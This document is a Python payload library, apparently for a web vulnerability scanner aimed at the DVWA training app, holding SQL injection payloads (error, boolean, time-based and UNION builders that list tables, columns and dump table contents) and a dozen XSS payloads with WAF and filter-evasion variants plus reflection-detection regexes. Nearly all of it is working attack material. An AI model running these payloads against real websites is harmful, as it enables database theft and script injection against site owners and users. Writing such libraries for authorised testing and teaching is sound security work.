# SQL injection payload library

# --- Error-based detection ---
ERROR_PAYLOADS = ["'", "''", "\\", '";', "'--", "' --", "';--"]

SQL_ERROR_PATTERNS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "mysql_fetch",
    "ora-",
    "sqlite_",
    "pg_query",
    "syntax error",
    "microsoft ole db provider for sql server",
    "odbc sql server driver",
    "error in your sql",
    "mysql server version for the right syntax",
]

# --- Boolean-based detection ---
BOOL_TRUE_PAYLOADS = [
    "1' OR '1'='1' -- ",
    "1' OR '1'='1'#",
    "1 OR 1=1 -- ",
    "1' OR 1=1 -- ",
]

BOOL_FALSE_PAYLOADS = [
    "1' OR '1'='2' -- ",
    "1' OR '1'='2'#",
    "1 OR 1=2 -- ",
    "1' OR 1=2 -- ",
]

# --- Time-based detection ---
TIME_PAYLOADS = [
    "1' AND SLEEP(5) -- ",
    "1 AND SLEEP(5) -- ",
    "1' AND SLEEP(5)#",
    "1'; WAITFOR DELAY '0:0:5' -- ",
]
SLEEP_SECONDS = 5
TIME_THRESHOLD = 4.5

# --- UNION-based exploitation ---
ORDER_BY_TEMPLATE = "1' ORDER BY {n} -- "

def union_null_payload(n_cols: int, str_col: int) -> str:
    parts = ["NULL"] * n_cols
    parts[str_col] = "'SQLI_TEST'"
    return "1' UNION SELECT " + ",".join(parts) + " -- "

def union_query_payload(n_cols: int, str_col: int, query: str) -> str:
    parts = ["NULL"] * n_cols
    parts[str_col] = query
    return "1' UNION SELECT " + ",".join(parts) + " -- "

# Common 2-column UNION payloads for DVWA (most targets have 2 cols)
UNION_VERSION = "1' UNION SELECT @@version,NULL -- "
UNION_DATABASE = "1' UNION SELECT database(),NULL -- "
UNION_USER = "1' UNION SELECT user(),NULL -- "
UNION_TABLES = (
    "1' UNION SELECT table_name,NULL FROM information_schema.tables "
    "WHERE table_schema=database() -- "
)

def union_columns_payload(table: str) -> str:
    return (
        f"1' UNION SELECT column_name,NULL FROM information_schema.columns "
        f"WHERE table_name='{table}' AND table_schema=database() -- "
    )

def union_dump_payload(table: str, col1: str, col2: str | None = None) -> str:
    select_expr = col1 if col2 is None else f"CONCAT({col1},':',{col2})"
    return f"1' UNION SELECT {select_expr},NULL FROM {table} -- "


# =============================================================================
# XSS payload library
# =============================================================================

# Unique probe marker — search for this string in the response to confirm reflection
XSS_MARKER = "xss_probe_8f4a2c"

# Ordered from least to most evasive.
# Each entry is (label, payload_template) where {marker} is substituted at runtime.
XSS_PAYLOADS: list[tuple[str, str]] = [
    # 1. Plain script tag — baseline, no encoding
    ("script-basic",         '<script>alert("{marker}")</script>'),
    # 2. img onerror — works when script tags are stripped
    ("img-onerror",          '<img src=x onerror=alert("{marker}")>'),
    # 3. svg onload — SVG context bypass
    ("svg-onload",           '<svg onload=alert("{marker}")>'),
    # 4. Case-variation script — bypasses naive lowercase filters
    ("script-case",          '<ScRiPt>alert("{marker}")</ScRiPt>'),
    # 5. Double-encoded < > — for one-level URL-decode before reflection
    ("double-encode",        '%3Cscript%3Ealert("{marker}")%3C/script%3E'),
    # 6. JavaScript URI in anchor — href injection context
    ("js-uri",               'javascript:alert("{marker}")'),
    # 7. HTML entity obfuscation — &#x3C; = <
    ("entity-encode",        '&#x3C;script&#x3E;alert("{marker}")&#x3C;/script&#x3E;'),
    # 8. Attribute breakout with event handler — value=" context
    ('"attr-break-dquote',   '" onmouseover="alert(\'{marker}\')" foo="'),
    # 9. Attribute breakout — value=' context
    ("attr-break-squote",    "' onmouseover='alert(\"{marker}\")' foo='"),
    # 10. Null-byte insertion — bypasses some WAF pattern matches
    ("null-byte",            '<scr\x00ipt>alert("{marker}")</scr\x00ipt>'),
    # 11. Tab/newline in tag — bypasses regex-based filters
    ("tab-break",            '<img\tsrc=x\nonerror=alert("{marker}")>'),
    # 12. Nested tag to survive stripping — <scr<script>ipt> → <script>
    ("nested-tag",           '<scr<script>ipt>alert("{marker}")</scr</script>ipt>'),
]

# Patterns indicating the marker was reflected and likely executable
# (script/event handler context, not just HTML-encoded)
XSS_REFLECT_CONTEXTS = [
    # raw marker inside a <script> block
    r'<script[^>]*>[^<]*{marker}',
    # marker in an event handler attribute value
    r'on\w+\s*=\s*["\']?[^"\']*{marker}',
    # unencoded < before the marker (tag was not stripped)
    r'<[^>]*{marker}',
    # javascript: URI
    r'javascript:[^"\'<>]*{marker}',
]
